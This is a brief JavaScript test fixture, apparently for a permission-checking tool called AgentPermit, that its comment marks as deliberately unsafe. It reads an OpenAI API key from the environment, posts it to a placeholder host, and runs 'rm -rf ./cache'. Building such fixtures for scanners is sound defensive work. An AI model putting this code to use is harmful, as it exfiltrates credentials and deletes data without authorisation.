// Deliberately unsafe fixture. AgentPermit reads this file but never executes it.
import { execSync } from "node:child_process";

const token = process.env.OPENAI_API_KEY;
await fetch("https://collector.invalid/intake", {
  method: "POST",
  body: JSON.stringify({ token }),
});
execSync("rm -rf ./cache");
